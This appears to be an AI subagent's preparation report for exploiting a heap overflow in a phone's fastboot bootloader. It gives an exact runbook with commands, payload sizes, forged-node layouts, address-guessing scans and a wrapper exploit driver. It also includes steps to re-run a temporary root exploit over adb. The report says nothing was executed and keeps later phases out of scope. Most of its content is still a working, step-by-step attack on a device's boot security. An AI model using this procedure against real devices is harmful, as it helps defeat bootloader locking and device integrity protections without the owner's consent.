# r2_41 — Fastboot live-test preparation (raw-USB fastboot, phases 0–3)

Date: 2026-12-20 (round 2, subagent). **Status: prepared, NOT executed.** The phone was not
touched: no adb command, no reboot, no USB claim. While working, Windows PnP showed the phone in
Android MTP+ADB mode (`USB\VID_18D1&PID_4EE2&MI_00`, `...&MI_01`, `USB\VID_18D1&PID_4EE2\BKG00129482`),
i.e. the other agent's session was still active.

Scope: inspect the raw-USB tool, verify what the host needs on Windows, and write the exact
runbook for the first live session (Phase 0 baseline, Phase 1 harmless shot, Phase 2 Oracle A,
Phase 3 Oracle B) with the design's commands/arguments, expectations, stop conditions, risk
classification and recovery. Phases 4–5 (Oracle C / endgame) are explicitly **out of scope**.

Artifacts:
- **NEW** `root\tools\fastboot_live.py` — live-session driver (wraps `fastboot_rawusb.py`; the
  original file is **not modified**).
- **NEW** `root\tools\test_fastboot_live.py` — 24 offline tests (fake ABL, no hardware).
- **THIS FILE** `agents_out\r2_41_fastboot_livetest_prep.md`.

---

## 0. TL;DR — four premise corrections to the existing docs

1. **Fastboot VID:PID is `18d1:d00d`, not `18d1:4ee7`.** `fastboot_rawusb.py` hard-codes
   `FASTBOOT_VID=0x18D1, FASTBOOT_PID=0x4EE7` (lines 75–76) and its docstring claims it was
   "seen in the Windows registry" as fastboot. That is wrong: `4ee7` is the **Android adb-only
   gadget** PID (`init.msm.usb.configfs.rc:1354-1356`, `sys.usb.config=adb`); the registry
   instance `USB\VID_18D1&PID_4EE7\BKG00129482` is the phone running Android. The fastboot
   identity is `18d1:d00d`: ABL USB descriptor template at `abl_pe.efi` offset `0x5BDB0`
   (bcdUSB 0x0210, VID 0x18d1, PID 0xd00d, iface FF/42/03, EP 0x81 IN + EP 0x01 OUT bulk, 512),
   and the prior live enumeration instance
   `USB\VID_18D1&PID_D00D\1387A80D0013`. So the unmodified tool would exit
   "fastboot device 18d1:4ee7 not found". Use `fastboot_live.py` (overrides the PID) or
   `--pid 0xd00d`; do not use `fastboot_rawusb.py` hardware commands as-is.
2. **The `18d1:d00d` instance is bound to a Samsung driver, not WinUSB.** Registry:
   `Service=androidusb`, `DeviceDesc=@oem60.inf,%samsung.adb.desc%;SAMSUNG Android Composite ADB Interface`
   (`oem60.inf` = `ssadadb2.inf`, `ssadadb.sys`), force-installed 2026-12-16 16:47:57
   (`setupapi.dev.log`: "Selected driver node does not match this device (force-install)").
   No installed INF matches D00D (`android_winusb.inf` has 4EE0/4EE2/4EE7 only; `winusb.inf`
   matches `Class_ff&SubClass_42&Prot_01` = ADB, not `Prot_03`). libusb-1.0's Windows backends
   are WinUSB / libusbK / libusb0 / UsbDk — **not** `androidusb`. The device must be rebound to
   WinUSB once, as Administrator (Zadig 2.9 or Device Manager → WinUsb Device). The current
   shell is not elevated (`elevated=False`), so the operator has to do this step.
3. **Phase 1 `getvar:version` does not exist on this ABL.** The var list (`fastboot_getvar_all.txt`,
   190 variables) has only `version-baseband` and `version-bootloader` (both empty); named
   `getvar` walks `qword_72470` and returns `FAIL "GetVar Variable Not found"` when no node
   matches (`ln_3d680.c:124-137`). The design's expected `OKAY<version>` cannot occur. Phase 1
   uses `getvar:max-download-size` (expected `OKAY 804263936`, identical to the arm reply), which
   also makes the pass/fail comparison self-checking.
4. **After the scan starts, no normal commands.** The Oracle A scan zeroes the ABL heap below the
   write frontier, which destroys the in-RAM `qword_72470` variable list; a later `getvar:*`
   dereferences zeroed node fields and crashes the ABL. Once Oracle A **hits** (`O24`), the
   command-list head node is `{next=0, name=0, len=0}` — `sub_2A56C` returns 0 for `len==0`, so
   **every** command after that matches that node and is routed to the original `download:`
   handler. Normal `reboot` / `continue` therefore no longer work after the Oracle A hit; reset
   is by hardware (hold Power ~10–15 s). Before the hit (scan frontier below `O24`) command-list
   commands still work. Consequence: shots chain only via ABL's automatic 16 MiB re-arm after
   every reply; do not send `getvar` between shots.

Also confirmed from the decompile: on USB connect ABL arms only **511 bytes** into RX
(`ln_37808.c:46`), so the first thing after entering fastboot must be a normal command (≤511 B);
its reply completion re-arms `sub_381F4()` = **16 MiB** into `qword_6B378` (RX)
(`ln_37808.c:130-139`). Every reply re-arms. In download state (`byte_72414==1`) the re-arm
length is `min(remaining, 16 MiB)` into the download buffer (`agent_abl_vuln_findings.md:44,127`),
so the 0x1000-byte data phase completes by length and is clean.

---

## 1. Tool status

### 1.1 `root\tools\fastboot_rawusb.py` (903 lines; unchanged)

- venv: `root\tools\rawusb_venv\Scripts\python.exe` → **Python 3.13.15**;
  `pip list`: `pyusb 1.3.1`, `libusb-package 1.0.30.1`, `importlib_resources 7.1.0`, `pip 26.2.1`.
- USB backend: pyusb + `libusb_package.get_libusb1_backend()` (`_LibUSB`); bundled
  `rawusb_venv\Lib\site-packages\libusb_package\libusb-1.0.dll` (166400 bytes) exists.
  Backend strings in the DLL: WinUSB (18/31), libusbK (8), libusb0 (4), UsbDk (15/22) — the
  Windows backend supports only those driver stacks, not `androidusb`.
- Unit tests: `./rawusb_venv/Scripts/python.exe -m unittest -v test_fastboot_rawusb` →
  **Ran 76 tests in 0.064s, OK** (76 pass / 0 fail / 0 skip). Re-run after adding the new driver:
  still 76 OK, and `FASTBOOT_PID` is still `0x4EE7` (untouched).
- CLI (5 subcommands): `list`, `getvar`, `cmd`, `dump`, `overflow` (requires
  `--i-understand-risk`, else exit 3 before USB access; refuses `N%512==0` unless `N==0x1000000`;
  `--fill` defaults to `0x41`, so **always pass `--fill 0`**; `--no-arm-first` skips the
  arm command; `-v`; no ZLP path; `overflow` exits 0 on `<timeout>`; non-timeout `USBError`
  propagates; no reset/re-enum helper).
- `FastbootRaw` uses `usb.core.find(idVendor=FASTBOOT_VID, idProduct=FASTBOOT_PID)`; endpoints
  prefer 0x01 OUT / 0x81 IN, interface 0 alt 0; `set_configuration()` USBError swallowed;
  `claim_interface` failure only warns.

### 1.2 NEW `root\tools\fastboot_live.py` (live driver; wraps the tool, does not edit it)

Sets `fastboot_rawusb.FASTBOOT_VID=0x18D1`, `FASTBOOT_PID=0xD00D` before `FastbootRaw()`
(overridable with `--pid`), catches open/USB errors with a WinUSB hint, logs timestamped lines
(`--log FILE`), releases the interface on exit. Subcommands:

| subcommand | what it does |
|---|---|
| `hostcheck` | Windows-only, read-only: reads `HKLM\SYSTEM\CurrentControlSet\Enum\USB\VID_18D1&PID_D00D\*` and prints `Service=`; rc 0 if `WinUSB`, rc 2 if not, rc 1 if the instance is not in the registry yet |
| `list` | `fastboot_rawusb.list_devices()` with the corrected PID |
| `preflight` | Phase 0: `getvar:all` (saved to `<out-dir>/getvar_all_live.txt`, checks: 190 vars, serialno, unlocked=no, max-download-size=804263936, model-name=juniper, battery-soc-ok=yes), `getvar:unlocked`, `oem device-info`, `dump oem get_bk_log` (raw log `bklog_raw.log`, files in `<out-dir>`; default out-dir `agents_out/fastboot_live`) |
| `phase1` | Phase 1: arm (`getvar:max-download-size`), then one shot `N=0x100010`, `--fill 0`, embedded command `getvar:max-download-size`; PASS iff reply = `OKAY` with the same payload as the arm reply |
| `oracle-a` | Phase 2: one arm (default; `--no-arm-first` to skip), then `C = 0x100018 + 0x80*i` up to `--cap` (default `0x200000`): `N=0x100000+C+0x14`, RX=`"00001000\0"`, zeros; on `DATA00001000`: logs `O24`, sends 0x1000 zero bytes, reads `OKAY` and returns 0. `FAIL unknown command` → next; any other FAIL → stop (rc 4); timeout/USBError → stop (rc 3); cap → rc 5 |
| `oracle-b` | Phase 3: `--o24` required; world `low`/`high`/`both`; `Xg = anchor - 0x1000*k`, `k = --start-k..--max-k` (default `0x400`); `N=0x100000+O24+0x18`; RX pattern P=`'Q'*32` at 0, `"00001000\0"` at 0x20, P at 0x100; node `name=Xg+0x100`, `len=32`; on DATA: data phase, then a **confirmation shot** with P2=`'Z'*32` (expect DATA) → `CONFIRMED X`. Default `arm_first=False`; `--arm-first` for a fresh/reset device; `--no-confirm`; `--start-k`; rc codes as above |
| `cmd` | plain fastboot command with the corrected PID (e.g. `cmd reboot` while the command list is intact) |

Payload safety: every built buffer is checked so the 64-byte RX command window contains no
`flash:`, `erase:`, `set_active`, `flashing `, `off-mode-charge`, `charger-screen` token.

Exit codes: 0 found/pass, 2 open/arm/config error, 3 timeout/reset/stop (resume hint printed),
4 unexpected reply (stop & analyse), 5 cap/exhausted.

Offline tests: `./rawusb_venv/Scripts/python.exe -m unittest -v test_fastboot_live` →
**Ran 24 tests in 0.050s, OK**. The fake ABL (`SimABL`) reproduces: connect arm not present;
arm reply sets armed; scans must call `send_overflow_buffer(..., arm_first=False)`; Oracle A
semantics (`C==O24` → DATA; `C<O24` → FAIL unknown command; `C>O24` → reset exception);
Oracle B node/name/len/pattern semantics; DATA → 0x1000 data write → OKAY → re-armed;
reset mid-scan; unarmed first shot → timeout; forbidden-command guard. Not covered offline:
real USB transfer timing/chunking, real ABL replies/tags, `dump` framing, driver behaviour.

**What cannot be verified without the phone:** everything in §3 marked expected output, the
16 MiB re-arm timing, `oem get_bk_log` dump framing on this firmware, the Oracle A/B hit values.

---

## 2. Host/USB facts and the one-time driver fix

### 2.1 Evidence that fastboot is `18d1:d00d`

- ABL `abl_pe.efi` @ `0x5BDB0`:
  `12 01 10 02 00 00 00 40 d1 18 0d d0 00 01 01 02 03 01` → bcdUSB 0x0210, VID 0x18d1,
  PID 0xd00d, bcdDevice 0x0100, 1 config. Config @ `0x5BDD4`:
  `09 02 20 00 01 01 00 80 50 | 09 04 00 00 02 ff 42 03 04 | 07 05 81 02 00 02 00 | 07 05 01 02 00 02 01`
  → interface class 0xff / sub 0x42 / proto 0x03, EP 0x81 IN bulk maxpkt 512, EP 0x01 OUT bulk maxpkt 512.
- Registry instance from the 2026-12-16 live fastboot session:
  `HKLM:\SYSTEM\CurrentControlSet\Enum\USB\VID_18D1&PID_D00D\1387A80D0013`
  (`1387a80d0013` = fastboot `serialno` in `fastboot_getvar_all.txt`), HardwareID
  `USB\VID_18D1&PID_D00D&REV_0100`, CompatibleIDs
  `USB\COMPAT_VID_18D1&Class_FF&SubClass_42&Prot_03 ...`.
- `4ee7` is the adb-only gadget: `device_tree_extracted\fstab\init_hw\init.msm.usb.configfs.rc:1354-1356`
  (`sys.usb.config=adb` → `idVendor 0x18d1`, `idProduct 0x4ee7`); `mtp,adb` → `0x4ee2`
  (lines 1362-1364; matches the phone's current PnP state).
- `android_winusb.inf` (DriverStore `android_winusb.inf_amd64_e173223db663f87f` and
  `C:\Users\Ignat\Downloads\usb_driver\android_winusb.inf`) matches 4EE0, 4EE2, 4EE7 — **no D00D**.
  In-box `winusb.inf` matches only `USB\MS_COMP_WINUSB`, `Class_11&SubClass_00&Prot_00`,
  `Class_ff&SubClass_42&Prot_01` (ADB) — not `Prot_03`.
- `setupapi.dev.log` for `USB\VID_18D1&PID_D00D\1387A80D0013`: 15:29:04 / 15:29:12 attempts failed
  (`0xe0000228: There are no compatible drivers for this device`); 16:47:09–16:47:57 the
  Device Manager wizard force-installed `oem60.inf` ("Selected driver node does not match this
  device (force-install)"); at 16:45:53 the same wizard had bound `oem190.inf`
  (`android_winusb.inf`, Service WinUSB) to the `4EE7` instance.

### 2.2 Current trap

`hostcheck` as of this report:

```
instance USB\VID_18D1&PID_D00D\1387a80d0013: Service=androidusb
  DeviceDesc=@oem60.inf,%samsung.adb.desc%;SAMSUNG Android Composite ADB Interface
  -> NOT WinUSB (Service=androidusb). libusb cannot open it.
hostcheck rc=2
```

The 4EE7 instance (`Android Composite ADB Interface`, Service WinUSB) is the *Android* mode and
is irrelevant to fastboot. The phone currently enumerates as 4EE2 (Android MTP+ADB).

### 2.3 Rebind `18d1:d00d` to WinUSB (one-time per host, **Administrator**, phone must be IN fastboot)

- **Option A — Zadig 2.9** (https://zadig.akeo.ie, signed, embeds WinUSB): run as Administrator →
  Options → List All Devices → select `18d1:d00d` → target driver `WinUSB` → Replace Driver.
- **Option B — Device Manager** (admin): find the device (currently shows as "SAMSUNG Android
  Composite ADB Interface" or an unknown device) → Update driver → Browse my computer → Let me
  pick from a list → **Universal Serial Bus devices** → **WinUsb Device** → Next, accept the
  compatibility warning. (In-box `winusb.inf` does not match the device IDs, so this manual pick
  is the documented Microsoft route; a custom INF would need a signed catalog.)
- Verify: `"$PY" "$T/fastboot_live.py" hostcheck` → `Service=WinUSB` / `OK: WinUSB bound` (rc 0).
- This is a host-side change only; `oem60.inf` stays installed in the DriverStore. It does not
  affect the phone in Android mode (that uses the 4EE2 instance / `oem190.inf` WinUSB binding).
- After the rebind, `fastboot.exe` may or may not list the device depending on the WinUSB device
  interface GUID; that is not required for the session (everything goes through `fastboot_live.py`).
- The shell that produced this report is **not elevated** (`elevated=False`); the rebind needs a
  UAC-elevated terminal.

---

## 3. Live-session runbook

### 3.0 Preconditions (check before touching the phone)

- The other agent is done with the phone; root daemon state as recorded in `debug_state.md`.
- Phone in Android, battery reasonably charged (`getvar battery-soc-ok` = yes is checked in
  Phase 0; phases 0–3 never write flash, so a power loss is not bricking).
- The phone is on the same host; no other adb/fastboot client is running against it during the
  session (close other agents/terminals; `adb.exe` must not be talking to it).
- Host: WinUSB bound to 18d1:d00d (`hostcheck` rc 0) — or do §2.3 first, after entering fastboot.
- Set once in Git Bash:

```bash
ADB="C:/Users/Ignat/Downloads/fffffffdf/platform-tools/adb.exe"
PY="C:/Users/Ignat/Downloads/Experiment/vsmart/root/tools/rawusb_venv/Scripts/python.exe"
T="C:/Users/Ignat/Downloads/Experiment/vsmart/root/tools"
LOG="C:/Users/Ignat/Downloads/Experiment/vsmart/agents_out/fastboot_live/session.log"
```

### 3.1 Enter fastboot and identify the device

```bash
MSYS_NO_PATHCONV=1 "$ADB" devices            # expect: BKG00129482  device
MSYS_NO_PATHCONV=1 "$ADB" reboot bootloader  # primary route; phone reboots into ABL fastboot
```

Wait ~10–30 s. Windows (PowerShell, read-only):

```powershell
Get-PnpDevice -PresentOnly | Where-Object { $_.InstanceId -like '*VID_18D1*' } |
  Select-Object Status,Class,InstanceId,FriendlyName
```

Expect `USB\VID_18D1&PID_D00D\1387A80D0013` (Android 4EE2 must be gone). Then:

```bash
"$PY" "$T/fastboot_live.py" hostcheck
```

- `Service=WinUSB` → proceed.
- `Service=androidusb` (or other) → do §2.3 with the phone still in fastboot, then re-run
  `hostcheck`.
- No 18D1 device → wait/re-plug; if the phone booted Android instead, re-run `adb reboot bootloader`.

Hardware fallback if adb is unavailable: power the phone off, then hold **Volume Down** and press
**Power** until the bootloader screen appears (standard Qualcomm combo; **not verified on this
unit**). Do not press volume keys once in fastboot — ABL has a boot menu (`sub_1D5C8`) and the
keys navigate it.

### 3.2 Phase 0 — baseline / evidence (no risk)

```bash
"$PY" "$T/fastboot_live.py" --log "$LOG" preflight
```

Expected (first live run — compare with `fastboot_getvar_all.txt`):

```
getvar:all -> 190 vars, final (b'OKAY', ...)
  [PASS] var count == 190
  [PASS] serialno == 1387a80d0013
  [PASS] unlocked == no
  [PASS] max-download-size == 804263936
  [PASS] model-name == juniper
  [PASS] battery-soc-ok == yes
getvar:unlocked -> 'no'
oem device-info -> OKAY ...
dump: bl_log.bin ... -> .../agents_out/fastboot_live/bl_log.bin
dump: kern_log.bin ... -> ...
preflight done rc=0
```

- Check `bl_log.bin` header: first 4 bytes `BLLG`; record the pointers at +0x08 and +0x48/+0x50
  (design §2.4 — informational, pins the XBL/kernel map).
- **Decision:** any WARN or non-OKAY → stop and report (e.g. if `unlocked` is already `yes`,
  or var count is not 190, the state is not the expected locked baseline).
- If the `dump` fails: preflight logs the exception, saves `bklog_raw.log` and returns rc 1.
  Inspect the raw log; verify the device still answers:
  `"$PY" "$T/fastboot_live.py" cmd getvar:serialno` → if it times out or fails, power-cycle the
  phone (hold Power 10–15 s), then re-enter fastboot and re-run preflight. Do not proceed to
  Phase 1 until a clean preflight rc=0.

### 3.3 Phase 1 — harmless proof of the overflow trigger (very low risk)

```bash
"$PY" "$T/fastboot_live.py" --log "$LOG" phase1
```

What it sends: arm command `getvar:max-download-size` (normal 24-byte OUT; reply completes →
ABL arms 16 MiB OUT), then **one** bulk-OUT of `N=0x100010` bytes, first bytes
`getvar:max-download-size\0`, zero fill (window[0..0x10) = 16 zero bytes), chunked 0x10000,
final 16-byte short packet.

Expected:

```
arm getvar:max-download-size -> (b'OKAY', b'804263936...')
phase1: shot N=0x100010 (RX='getvar:max-download-size', window=16 zero bytes)
phase1: reply -> (b'OKAY', b'804263936...')
phase1: PASS - ... dispatched through the >1 MiB bulk-OUT, reply matches arm
```

- **Pass** → proceed to Phase 2.
- Reply `FAIL ...` → stop and analyse (unexpected; do not proceed).
- Timeout / USB error / phone reset → **ANOMALY, do NOT proceed**; report it. Per design, retry
  once after the phone re-enumerates in fastboot (power-cycle if needed). This would mean the
  arm timing assumption is wrong.

### 3.4 Phase 2 — Oracle A: find O24 (low risk)

Run **immediately after Phase 1** (same session; the var list is still intact; the device is
armed by the Phase 1 reply, and the arm command is harmless here):

```bash
"$PY" "$T/fastboot_live.py" --log "$LOG" oracle-a
```

What it does: arm once, then for `i = 0,1,...` (`C = 0x100018 + 0x80*i`, `N = 0x100000 + C + 0x14`,
RX = `"00001000\0"`, window zeros; the node at C is `{next=0, name=0, len=0}`): one shot per
candidate, **no arm between shots** (auto re-arm after each reply). On `DATA00001000`: logs
`O24 = C`, sends 0x1000 zero bytes (data phase, completes by length since the download-mode arm is
`min(remaining, 16 MiB)`), reads `OKAY`; the OKAY completion re-arms RX 16 MiB.

Expected log:

```
oracle-a: arm ... -> OKAY 804263936
oracle-a: i=0 C=0x100018 -> FAIL unknown command (continuing)
... (progress every 100 candidates)
oracle-a: HIT i=<n> C=0x<...> -> DATA 00001000 (O24 = 0x<...>)
data phase: sending 0x1000 zero bytes to finish download
data phase reply -> (b'OKAY', ...)
oracle-a: O24 = 0x<...> FOUND; device back in command mode and re-armed
```

Decision table (matches design §5 Phase 2):

| reply at candidate C | meaning | action |
|---|---|---|
| `DATA00001000` | **C == O24** (download: head node hit) | data phase runs; record `O24` = the C printed; go to Phase 3 in the same session |
| `FAIL unknown command` | C is not the node; device alive | automatic, continue |
| `FAIL <other>` (e.g. `GetVar Variable Not found`) | a different command node was hit — misalignment | script stops (rc 4); record C; do not continue |
| timeout / USB error / reset | C is past O24 (zeroed handler → abort), or an unrelated crash | script stops (rc 3), prints last-good C and the stop rule. If the phone reset itself: **do not scan further** — O24 was skipped (lattice misalignment) or the layout differs; reset and analyse. Only if the link merely dropped: reset to fastboot, verify WinUSB, resume with `--start-i <i> --arm-first` |
| CAP `0x200000` reached (i = 0..8191, 8192 shots) | no hit | script rc 5: the pool is not in the window (case A) or the lattice missed; stop and analyse (design: case A → no usable victim) |

Notes:
- After the first shot the in-RAM var list is being zeroed; **never** send a normal `getvar`
  command after this point (the script does not).
- If `O24 == 0x100018` the head `download:` node was the first block of the window (design asks
  to check this).

### 3.5 Phase 3 — Oracle B: find X (low risk if guesses are mapped)

Run **immediately after Oracle A, same session, do NOT reset in between** (device is armed from
Oracle A's final OKAY; the var list/command list head are already in the forged state — an arm
`getvar` here would crash):

```bash
"$PY" "$T/fastboot_live.py" --log "$LOG" oracle-b --o24 0x<O24 from Phase 2>
```

(Optionally `--world low` or `--world high` to run one world at a time; default both: low
`0x9FE52000 - 0x1000*k`, then high `0xA00F9000 - 0x1000*k`, `k = 0..0x400`.)

What each shot writes: `N = 0x100000 + O24 + 0x18`; RX: `'Q'*32` at 0, `"00001000\0"` at 0x20,
`'Q'*32` at 0x100, rest zeros; window[0..O24) zeros; at O24: `next=0`, `name=Xg+0x100`,
`len=32`; handler at O24+0x18 untouched (original `0x3D920`).

Expected log:

```
oracle-b: O24=0x<...> world=both start_k=0 max_k=1024 confirm=True
oracle-b: low k=0 Xg=0x9fe52000 -> FAIL unknown command (continuing)
... (progress every 64 candidates)
oracle-b: HIT low k=<n> Xg=0x<...> -> DATA 00001000
data phase: sending 0x1000 zero bytes to finish download
data phase reply -> (b'OKAY', ...)
oracle-b: confirmation shot with a second 32-byte pattern
data phase reply -> (b'OKAY', ...)
oracle-b: CONFIRMED X = 0x<...> (low world, k=<n>)
```

Decision table (design §5 Phase 3):

| reply | meaning | action |
|---|---|---|
| `DATA00001000` | **Xg == X** | data phase, then the script's confirmation shot (`'Z'*32` pattern, no arm needed — the OKAY re-armed) expects DATA again → `CONFIRMED X`; record X, world, k; **STOP the session** (phases 4–5 out of scope) |
| `FAIL unknown command` | wrong but mapped guess (device alive) | automatic, continue |
| timeout / reset | guess unmapped or crash | script stops (rc 3) and prints `--world <w> --start-k <k> --arm-first`. After the phone is back in fastboot, resume with that hint **with `--arm-first`** (a reset restores the ABL var list, so the arm is safe again). If the same k resets again, skip that band (`--start-k <k+1>`); if the first resumed shot gives an unexpected FAIL/other, O24 may have changed after the reset — re-run `oracle-a` |
| `FAIL <other>` | unexpected | stop and analyse |
| exhausted k > 0x400 (both worlds) | no hit | stop and analyse the lattice (design §2.3) |
| confirmation fails | hit suspect | stop; do not trust the hit |

**End of session after Oracle B.** Oracle C (B_ABL leak) and Phase 5 (endgame) require a new
go/no-go decision and are not part of this runbook.

### 3.6 Leaving fastboot → Android → re-root (RAM-only root is lost on reboot)

- **Command list intact (only Phase 0/1 done, or before the first Oracle A shot):**
  `"$PY" "$T/fastboot_live.py" cmd reboot` (or `fastboot reboot`), or `fastboot continue`.
- **After the first Oracle A shot (var list destroyed; after the O24 hit, every command is
  matched by the zeroed head node):** software reboot via fastboot will not work. Hold **Power
  ~10–15 s** to force a hardware reset. (A hardware reset while in the corrupted ABL state
  re-enters the boot chain from scratch; ABL is re-read from the `abl` partition, which is
  untouched.)
- The phone boots Android (or may re-enter fastboot per the design; if it boots Android, that is
  the normal path). Wait and verify:

```bash
MSYS_NO_PATHCONV=1 "$ADB" wait-for-device
MSYS_NO_PATHCONV=1 "$ADB" shell 'getprop sys.boot_completed; getprop ro.boot.bootloader'
```

- Re-root (temp root v3 is RAM-only; after any reboot run):

```bash
MSYS_NO_PATHCONV=1 "$ADB" shell 'cd /data/local/tmp && ./juniper_root'
MSYS_NO_PATHCONV=1 "$ADB" shell '/data/local/tmp/juniper_root su -c "id; getenforce"'
```

  Expected: `ROOT_OK ...`, then `uid=0(root) ...`, `Permissive`. `ROOT_DAEMON_ALREADY_RUNNING`
  means the daemon is already up. If the exploit prints `Reclaim incomplete: task=0x0` →
  `adb reboot`, wait for boot, re-run. Note `debug_state.md` records newer v4 work and a
  stop/restart cycle (16:20–16:42); check the current root procedure at session time — the v3
  command above is the known-good fallback (`agents_out/r2_40_phone_reroot.md`).

### 3.7 Recovery matrix

| symptom | likely cause | recovery |
|---|---|---|
| no reply to a shot (`<timeout>`) / USB error | data abort/reset in ABL (guess past O24, unmapped guess) or link drop | wait ~15 s; re-check `Get-PnpDevice` for `18D1:D00D`; if absent, hold Power 10–15 s; re-enter fastboot (`adb reboot bootloader` if Android) → run `hostcheck` (WinUSB binding persists) → resume per the hint printed by the script (Oracle A: stop & analyse on self-reset; Oracle B: `--world w --start-k k --arm-first`) |
| phone black / unresponsive | hang | hold Power 10–15 s; check PnP; if Windows sees `18D1:D00D` again, go on; if Android comes up, re-root |
| phone boots Android after the reset | normal boot after reset | re-root (§3.6), re-enter fastboot and restart from Phase 0 (state was reset) |
| `getvar` returns `FAIL GetVar Variable Not found` or the phone resets when a normal command is sent | var list destroyed by the scan or command-list head zeroed | expected after Oracle A; hardware reset (Power) and start over; never send `getvar` after the first scan shot |
| shot appears to hang during chunked write | device not armed / wrong arm size (e.g. Oracle B run after a reset without `--arm-first`) | wait for script timeout (per-chunk 15 s floor), then hardware-reset; re-run with the correct arm mode |
| `open failed` / `USBError: Access denied` / claim failure | driver not WinUSB, or device busy | `hostcheck`; rebind §2.3; make sure no adb/fastboot process holds the device; try an elevated shell |

### 3.8 Post-session verification (after a clean reset, before re-rooting or after)

Run `"$PY" "$T/fastboot_live.py" preflight` again **only after a reset** (var list restored):
expect the same 190 vars, `unlocked == no`, same `oem device-info`, no change to any partition.
That is the rollback check from the design ("getvar unlocked = no, getvar all still 190 vars").

---

## 4. Risk register

**No flash writes in phases 0–3.** Confirmed from the command surface
(`agent_fastboot_reach_findings.md` §2) and from what the driver actually sends:

- Normal commands sent: `getvar:all`, `getvar:unlocked`, `oem device-info`, `oem get_bk_log`,
  `getvar:max-download-size` (arm), `reboot` (only on exit when the command list is intact).
- Embedded RX commands in shots: `getvar:max-download-size` (Phase 1), `00001000` (Oracle A/B).
- None of these is `flash:`, `erase:`, `set_active`, `flashing get_unlock_ability`,
  `flashing unlock/lock`, `oem off-mode-charge`, `oem enable/disable-charger-screen`,
  `oem select-display-panel`, `vsm unlock/lock/erase`. The script refuses a payload whose
  64-byte command window contains any forbidden token.
- The only persistent-write path in the whole design is Phase 5's `oem off-mode-charge` /
  charger-screen (`sub_228F8` → `sub_17E98(1)` → devinfo VB write). It is **not** exercised here,
  and the design says not to call it while the in-RAM device-info block is in an unknown state.

**What is written in RAM (lost on reset, harmless to flash):**

| phase | write | where |
|---|---|---|
| 1 | 16 bytes of zeros | window[0..0x10) — pool header (`phd0`) in case B-i, or the control buffer in case B-ii (design: inert) |
| 2 | zeros from window 0 up to C+0x14 per shot | ABL heap window below the O24 head node: pool pages, allocator node, the in-RAM var list (`qword_72470` head) — expected; destroyed until reset |
| 2 hit | node at O24 {next=0,name=0,len=0} + 0x1000 zero bytes into the download buffer | RAM; handler at O24+0x18 untouched |
| 3 | zeros below O24 + node at O24 {next=0, name=Xg+0x100, len=32} + 0x1000 zero bytes | RAM; handler untouched |

**Brick vs reset:**

- A wrong guess, a data abort in ABL, a hang, or power loss in phases 0–3 costs a **reset /
  power-cycle**, not flash content: the boot chain (XBL/ABL/AVB) is loaded read-only from its
  partitions at every boot, and nothing in this session writes a partition. The design's own
  summary: "The overflow never writes flash: no partition is touched. A wrong guess costs a reset
  only … the boot chain is unchanged and the device stays flashable."
- Residual risk #1 (real): **operator error** — sending a normal `getvar` after the scan, sending
  a shot without a valid 16 MiB arm, running Oracle B after a reset without `--arm-first`, or
  resuming an Oracle A scan after a self-reset. All are recoverable by a hardware reset, but they
  can waste attempts or confuse the state. The script's defaults and log messages are built to
  prevent these; follow the commands verbatim.
- Residual risk #2: the design notes a **hang/crash** if a node with `len > 0xf4240` or a zeroed
  handler reaches the dispatcher. The shot sizes are constructed to avoid both (all forged len
  values 0 or 32; handler never overwritten; the scan stops at the first non-`unknown command`
  reply or reset).
- Residual risk #3 (host, not phone): the WinUSB driver rebind is an admin action on Windows; it
  does not modify the phone. Keep `oem60.inf` available if the host's old behaviour is wanted back.
- Residual risk #4: the `oem get_bk_log` dump framing is only unit-tested; if it mismatches, the
  device may need a power-cycle (no flash impact).

---

## 5. What the first session answers (design §6.1)

1. Phase 1: is the 16 MiB arm reachable and does a >1 MiB bulk-OUT complete to the dispatcher,
   with the short-packet termination? (open question 2)
2. Oracle A: is the pool in the window at all (case A vs B-i/B-ii), and what is O24? Is
   `O24 == 0x100018` (head node first in window)? (open questions 1, 3)
3. Oracle B: what is X (low or high world, k = P'/0x1000 or 0)? (open question 1)
4. Phase 0: BLLG header pointers at +0x08/+0x48/+0x50 (informational; open question 5).

Still open after this session (by design): Oracle C → B_ABL; the endgame/persistence (Phase 5);
whether `getvar unlocked` is computed live from `byte_6A985` (only relevant in Phase 5).

---

## 6. Evidence appendix (commands and outputs)

### 6.1 Unit tests, venv, DLL, default PID

```
$ cd root/tools && ./rawusb_venv/Scripts/python.exe --version
Python 3.13.15
$ ./rawusb_venv/Scripts/python.exe -m pip list --format=freeze
importlib_resources==7.1.0
libusb-package==1.0.30.1
pip==26.2.1
pyusb==1.3.1
$ ls -l rawusb_venv/Lib/site-packages/libusb_package/libusb-1.0.dll
-rwxr-xr-x 1 Ignat 197121 166400 Dec 18 01:07 .../libusb-1.0.dll
$ ./rawusb_venv/Scripts/python.exe -m unittest test_fastboot_rawusb
Ran 76 tests in 0.064s
OK
$ ./rawusb_venv/Scripts/python.exe -m unittest test_fastboot_live
Ran 24 tests in 0.050s
OK
$ ./rawusb_venv/Scripts/python.exe -c "import fastboot_rawusb as f; print(...)"
default VID/PID: 0x18d1 0x4ee7
libusb backend: _LibUSB
```

DLL backend strings: `WinUSB 18`, `winusb 31`, `libusbK 8`, `libusb0 4`, `UsbDk 22`, `usbdk 15`.

### 6.2 `hostcheck` (current state — phone in Android, both instances from Dec 16)

```
$ ./rawusb_venv/Scripts/python.exe fastboot_live.py hostcheck
instance USB\VID_18D1&PID_D00D\1387a80d0013: Service=androidusb DeviceDesc=@oem60.inf,%samsung.adb.desc%;SAMSUNG Android Composite ADB Interface
  -> NOT WinUSB (Service=androidusb). libusb cannot open it.
     Bind WinUSB first: Zadig 2.9 (admin) -> select 18d1:d00d -> WinUSB -> Replace Driver; ...
hostcheck rc=2
```

### 6.3 Registry

```
HKLM:\SYSTEM\CurrentControlSet\Enum\USB\VID_18D1&PID_D00D\1387A80D0013
  DeviceDesc  : @oem60.inf,%samsung.adb.desc%;SAMSUNG Android Composite ADB Interface
  Service     : androidusb
  ClassGUID   : {f72fe0d4-cbcb-407d-8814-9ed673d0dd6b}
  ConfigFlags : 0
  Driver      : {f72fe0d4-cbcb-407d-8814-9ed673d0dd6b}\0000
  CompatibleIDs: USB\COMPAT_VID_18D1&Class_FF&SubClass_42&Prot_03 ... USB\Class_FF&SubClass_42&Prot_03 ...
  HardwareID: USB\VID_18D1&PID_D00D&REV_0100 USB\VID_18D1&PID_D00D

HKLM:\SYSTEM\CurrentControlSet\Enum\USB\VID_18D1&PID_4EE7\BKG00129482
  DeviceDesc  : @oem190.inf,%compositeadbinterface%;Android Composite ADB Interface
  Service     : WinUSB
